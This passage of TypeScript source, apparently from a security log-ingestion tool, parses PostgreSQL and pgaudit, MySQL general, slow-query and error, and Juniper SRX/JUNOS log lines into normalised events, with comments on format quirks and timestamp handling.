    // PG logs the client IP in messages like "host=192.168.1.100 port=54321"
    // — promote it to sourceIp so the gate sees it.
    const ipFromMsg = msg.match(/\bhost=(\d{1,3}(?:\.\d{1,3}){3})/)?.[1] ?? extractIPs(msg)[0];
    // Connection messages name the role as 'user=appuser'; auth failures
    // quote it: 'password authentication failed for user "admin"'.
    const userFromMsg = msg.match(/\buser=([^\s,;]+)/)?.[1]
      ?? msg.match(/\buser\s+"([^"]+)"/)?.[1];
    // The leading verb of the log message is the canonical PG operation.
    const pgAction = /\bstatement:/.test(msg) ? "statement"
      : /^connection (?:authorized|received)/.test(msg) ? "connect"
      : /^disconnection/.test(msg) ? "disconnect"
      : /authentication failed/.test(msg) ? "auth_failed"
      : undefined;
    // ── pgaudit ──────────────────────────────────────────────────────────────
    // pgaudit writes a documented CSV payload after `AUDIT: `:
    //   AUDIT_TYPE,STATEMENT_ID,SUBSTATEMENT_ID,CLASS,COMMAND,OBJECT_TYPE,
    //   OBJECT_NAME,STATEMENT,PARAMETER
    // None of it was read. A `READ,SELECT,TABLE,public.cardholders` — the exact
    // event pgaudit is deployed to produce — arrived as one prose string with
    // no action, so the class, the command and the table touched were not
    // queryable and no rule could group by object or by statement class.
    //
    // Split by hand rather than by regex: the STATEMENT field is quoted and
    // routinely contains commas, and a quote-aware regex over attacker-supplied
    // SQL is the shape this repo already has a ReDoS gate for.
    const pgAuditBody = msg.startsWith("AUDIT: ") ? msg.slice(7) : undefined;
    const pgAuditCols = (() => {
      if (pgAuditBody === undefined) return undefined;
      const out: string[] = [];
      let cur = "", inQ = false;
      for (let i = 0; i < pgAuditBody.length && out.length < 12; i++) {
        const ch = pgAuditBody[i];
        if (inQ) {
          if (ch === '"') { if (pgAuditBody[i + 1] === '"') { cur += '"'; i++; } else inQ = false; }
          else cur += ch;
        } else if (ch === '"') inQ = true;
        else if (ch === ",") { out.push(cur); cur = ""; }
        else cur += ch;
      }
      out.push(cur);
      return out;
    })();
    // Positions are fixed by the format above; a payload that is too short to
    // reach them is left alone rather than read at a guess.
    const pgAuditFields = (() => {
      if (!pgAuditCols || pgAuditCols.length < 7) return undefined;
      const [, stmtId, , cls, cmd, objType, objName, statement] = pgAuditCols;
      const f: Record<string, string | number> = {};
      if (cls) f.auditClass = cls.slice(0, 32);
      if (cmd) f.command = cmd.slice(0, 64);
      if (objType) f.objectType = objType.slice(0, 32);
      if (objName) f.objectName = canonicalObjectIdentity(objName); // identity, not display — see M-05
      if (statement) f.statement = statement.slice(0, 500);
      if (stmtId && /^\d{1,10}$/.test(stmtId)) f.statementId = Number(stmtId);
      return Object.keys(f).length ? f : undefined;
    })();
    // pg[1] ends with a tz abbreviation. V8's Date only understands a few US ones
    // (UTC/GMT/EST/PST/…); CET/IST/JST/MSK/AEST/… yield Invalid Date, and the
    // wrapper then silently replaces the real event time with ingest time (which
    // breaks correlation windows). Guard: try as-is, else strip the trailing tz
    // token and parse the wall-clock time, else fall back to now.
    const pgTs = (() => {
      let d = new Date(pg[1]);
      if (isNaN(d.getTime())) d = new Date(pg[1].replace(/\s+[A-Za-z]+$/, ""));
      return isNaN(d.getTime()) ? new Date() : d;
    })();
    return {
      timestamp: pgTs,
      source: "postgresql",
      level: /ERROR|FATAL|PANIC/.test(pg[4]) ? "error" : /WARNING/.test(pg[4]) ? "warn" : "info",
      category: "database",
      message: msg,
      // PG can wrap the user@db tag in '[…]' (audit-only builds). Strip
      // any leading bracket so 'pgAudit:[admin@prod]' becomes 'admin'.
      user: safeUser((pg[3] && pg[3].includes("@") ? pg[3].split("@")[0] : pg[3])?.replace(/^[\[\(]+/, "") || userFromMsg || undefined),
      sourceIp: safeIp(ipFromMsg),
      port: safePort(msg.match(/\bport=(\d+)/)?.[1]),
      // pgaudit's COMMAND is the operation the server actually ran, and it is a
      // better answer than the generic "statement" this fell back to.
      action: (typeof pgAuditFields?.command === "string" && pgAuditFields.command
        ? pgAuditFields.command.toLowerCase() : undefined) ?? pgAction,
      fields: pgAuditFields,
      rawLine: line,
      parserUsed: "postgresql",
    };
  }

  // MySQL general query log: '<ISO-ts>Z\t   <thread-id> <Command>\t<argument>'
  //   2026-03-20T08:15:22.998877Z	   45 Connect	app_user@10.0.3.14 on appdb using SSL/TLS
  // Command is from MySQL's fixed set — anchoring on it keeps this from
  // claiming k8s event dumps, which share the '<ts> <count> <Word>' prefix.
  const mysqlGen = line.match(/^(\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2}(?:\.\d+)?Z?)\s+(\d+)\s+(Connect|Quit|Query|Init DB|Change user|Ping|Shutdown|Statistics|Refresh|Field List|Kill|Prepare|Execute|Close stmt|Reset stmt|Fetch|Daemon|Binlog Dump|Sleep)\b\s*(.*)/);
  if (mysqlGen) {
    const [, ts, threadId, command, arg] = mysqlGen;
    // Connect lines carry 'user@host on db' — surface both for auth rules.
    const connM = arg.match(/^(\S+?)@(\d{1,3}(?:\.\d{1,3}){3}|[\w.-]+)\s/);
    return {
      timestamp: vendorTime(ts),
      source: "mysql",
      level: /Kill|Shutdown/i.test(command) ? "warn" : "info",
      category: "database",
      message: `[thread ${threadId}] ${command} ${arg}`.trim(),
      user: safeUser(connM?.[1]),
      sourceIp: safeIp(connM && /^\d/.test(connM[2]) ? connM[2] : extractIPs(arg)[0]),
      action: command.toLowerCase().replace(/\s+/g, "_"),
      rawLine: line,
      parserUsed: "mysql",
    };
  }

  // MySQL slow query: # Time: 2026-03-20T08:15:22.123456Z  # User@Host: user[user] @ host []
  if (line.startsWith("# Time:") || line.startsWith("# User@Host:")) {
    // '# User@Host: report_user[report_user] @ dbhost [10.0.3.20]' — the
    // authenticated account plus the client host/IP of the slow session.
    const uh = line.match(/#\s*User@Host:\s*(\S+?)\[[^\]]*\]\s*@\s*([\w.-]*)\s*\[([\d.]*)\]/);
    return {
      timestamp: new Date(),
      source: "mysql",
      level: "warn",
      category: "database",
      message: line,
      user: safeUser(uh?.[1]),
      sourceIp: safeIp(uh?.[3] || (uh?.[2] && /^\d{1,3}(?:\.\d{1,3}){3}$/.test(uh[2]) ? uh[2] : undefined)),
      rawLine: line,
      parserUsed: "mysql",
    };
  }

  // v13 QA bug #4: standard MySQL error log format:
  //   2026-06-01T12:34:56.789012Z 12 [ERROR] [MY-001045] Access denied for user 'foo'@'1.2.3.4'
  //   2026-06-01T12:34:56.789012Z 0  [Warning] Aborted connection 5 to db: '...'
  // Previously parseDatabaseLog only matched PostgreSQL + MySQL slow query
  // — the actual auth/error path returned null, fell through to generic
  // raw, scored 0, got dropped. Match the standard error format here.
  // Accept both the modern T+fractional+Z timestamp (MySQL 8) and the
  // older space-separated 'YYYY-MM-DD HH:MM:SS' form (MariaDB / MySQL 5.x).
  // Timestamp accepts both 'HH' and MariaDB's space-padded single-digit
  // hour ('2023-10-15  3:22:41').
  // Two shapes, because MySQL drops its own timestamp when it logs to the system
  // log: `log_sink_syseventlog` leaves the time to syslog and emits only
  // `[ERROR] [MY-010311] [Server] …`. The anchored match below therefore never
  // saw a server configured that way, and `Access denied for user
  // 'root'@'203.0.113.9'` — a failed root login from outside — reached no parser
  // that could name the account.
  //
  // The fallback requires MySQL's OWN error code, `[MY-` followed by six digits,
  // immediately after the severity. That code is the product's unambiguous
  // marker, so nothing here is inferred from a token invented for the probe; a
  // line without it is left alone.
  const mysqlErr = line.match(/^(\d{4}-\d{2}-\d{2}[T\s]\s?\d{1,2}:\d{2}:\d{2}(?:\.\d+)?Z?)\s+\d+\s+\[(ERROR|Warning|Note|System|INFO)\](?:\s+\[[^\]]+\])?\s+(.*)/)
    ?? line.match(/()\[(ERROR|Warning|Note|System|INFO)\]\s+\[MY-\d{6}\](?:\s+\[[^\]]+\])?\s+(.*)/);
  if (mysqlErr) {
    const lvl = mysqlErr[2].toLowerCase();
    const body = mysqlErr[3];
    // Three observed shapes for the client identity in MySQL error logs:
    //   "for user 'admin'@'1.2.3.4'"
    //   "user: admin host: 1.2.3.4"
    //   "from 1.2.3.4"
    let ip: string | undefined = (body.match(/'([^']+)'@'(\d{1,3}(?:\.\d{1,3}){3})'/) || [])[2];
    let usr: string | undefined = (body.match(/'([^']+)'@'\d/) || [])[1];
    // MariaDB quotes the identity tokens: "user: 'appuser' host: '10.0.3.55'"
    if (!ip) ip = body.match(/\bhost:\s*'?(\d{1,3}(?:\.\d{1,3}){3})/i)?.[1];
    if (!usr) usr = body.match(/\buser:\s*'?([^\s,;']+)/i)?.[1];
    if (!ip) ip = extractIPs(body)[0];
    return {
      // Empty on the syseventlog shape — the server stated no time there, so
      // read it from whatever framing carried the line rather than inventing
      // one. The BSD re-dispatch prefers the syslog envelope's time over a
      // near-now value, which is what a relayed record ends up with.
      timestamp: mysqlErr[1] ? vendorTime(mysqlErr[1]) : vendorTime(extractTimestamp(line)),
      source: "mysql",
      level: lvl === "error" ? "error" : lvl === "warning" ? "warn" : "info",
      category: "database",
      message: body,
      sourceIp: safeIp(ip),
      user: safeUser(usr),
      rawLine: line,
      parserUsed: "mysql-error",
    };
  }

  return null;
}

// ══════════════════════════════════════════════════════════════════════════════
// 31. Juniper SRX / Netscreen / JUNOS
// ══════════════════════════════════════════════════════════════════════════════

export function parseJuniper(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  { const sdForm = readJuniperStructuredData(line); if (sdForm) return sdForm; }
  // RT_FLOW - RT_FLOW_SESSION_DENY 10.0.0.1/12345->192.168.1.1/80
  const rtFlow = line.match(/RT_FLOW[_-](\w+).*?(\d+\.\d+\.\d+\.\d+)\/(\d+)->(\d+\.\d+\.\d+\.\d+)\/(\d+)/);
  if (rtFlow) {
    // The RT_FLOW session format carries the IP protocol id as the first
    // standalone small integer after the address pair(s): CREATE/CLOSE have
    // "... <nat-src-rule> <nat-dst-rule> 6 <policy> ..." while DENY has
    // "... <service> 6(0) <policy> ...".
    const protoNum = line.match(/->\S+\s.*?(?<=\s)(\d{1,3})(?:\(\d+\))?(?=\s)/)?.[1];
    const protocol = protoNum === "6" ? "tcp" : protoNum === "17" ? "udp" : protoNum === "1" ? "icmp" : protoNum;
    return {
      timestamp: new Date(), source: "juniper", level: /DENY|CLOSE/.test(rtFlow[1]) ? "warn" : "info",
      category: "firewall", message: line, sourceIp: safeIp(rtFlow[2]), destinationIp: safeIp(rtFlow[4]),
      port: safePort(rtFlow[5]), protocol, action: /DENY/.test(rtFlow[1]) ? "blocked" : "allowed",
      rawLine: line, parserUsed: "juniper",
    };
  }
  // JUNOS mgd UI audit events:
  //   mgd[4410]: UI_LOGIN_EVENT: User 'netops' login, class 'super-user'
  //   [12345], ssh-connection '10.20.30.40 51234 10.20.30.1 22', ...
  const ui = line.match(/UI_(LOGIN|LOGOUT|AUTH|CMDLINE_READ|COMMIT)\w*:\s*(.*)/);
  if (ui) {
    const evt = ui[1];
    const user = ui[2].match(/[Uu]ser\s+'([^']+)'/)?.[1] ?? ui[2].match(/\buser\s+(\S+)/i)?.[1];
    const isFail = /fail|denied|error/i.test(ui[2]);
    return {
      timestamp: new Date(), source: "juniper",
      level: isFail ? "warn" : "info",
      category: evt === "COMMIT" || evt === "CMDLINE_READ" ? "audit" : "authentication",
      message: ui[0].substring(0, 400),
      sourceIp: safeIp(extractIPs(ui[2])[0]),
      user: safeUser(user),
      action: evt === "LOGIN" ? (isFail ? "login_failed" : "login") : evt === "LOGOUT" ? "logout" : evt === "COMMIT" ? "config_change" : evt === "CMDLINE_READ" ? "command" : evt.toLowerCase(),
      rawLine: line, parserUsed: "juniper",
    };
  }
  // JUNOS syslog: hostname RT_IDS: ...
  if (/\b(RT_FLOW|RT_IDS|RT_UTM|KERN|UI_|CHASSISD|SNMPD)\b/.test(line)) {
    return {
      timestamp: new Date(), source: "juniper", level: /RT_IDS|ATTACK|DENY/.test(line) ? "warn" : "info",
      category: /RT_IDS/.test(line) ? "ids" : "firewall", message: line,
      sourceIp: safeIp(extractIPs(line)[0]), destinationIp: safeIp(extractIPs(line)[1]),
      rawLine: line, parserUsed: "juniper",
    };
  }
  return null;
}
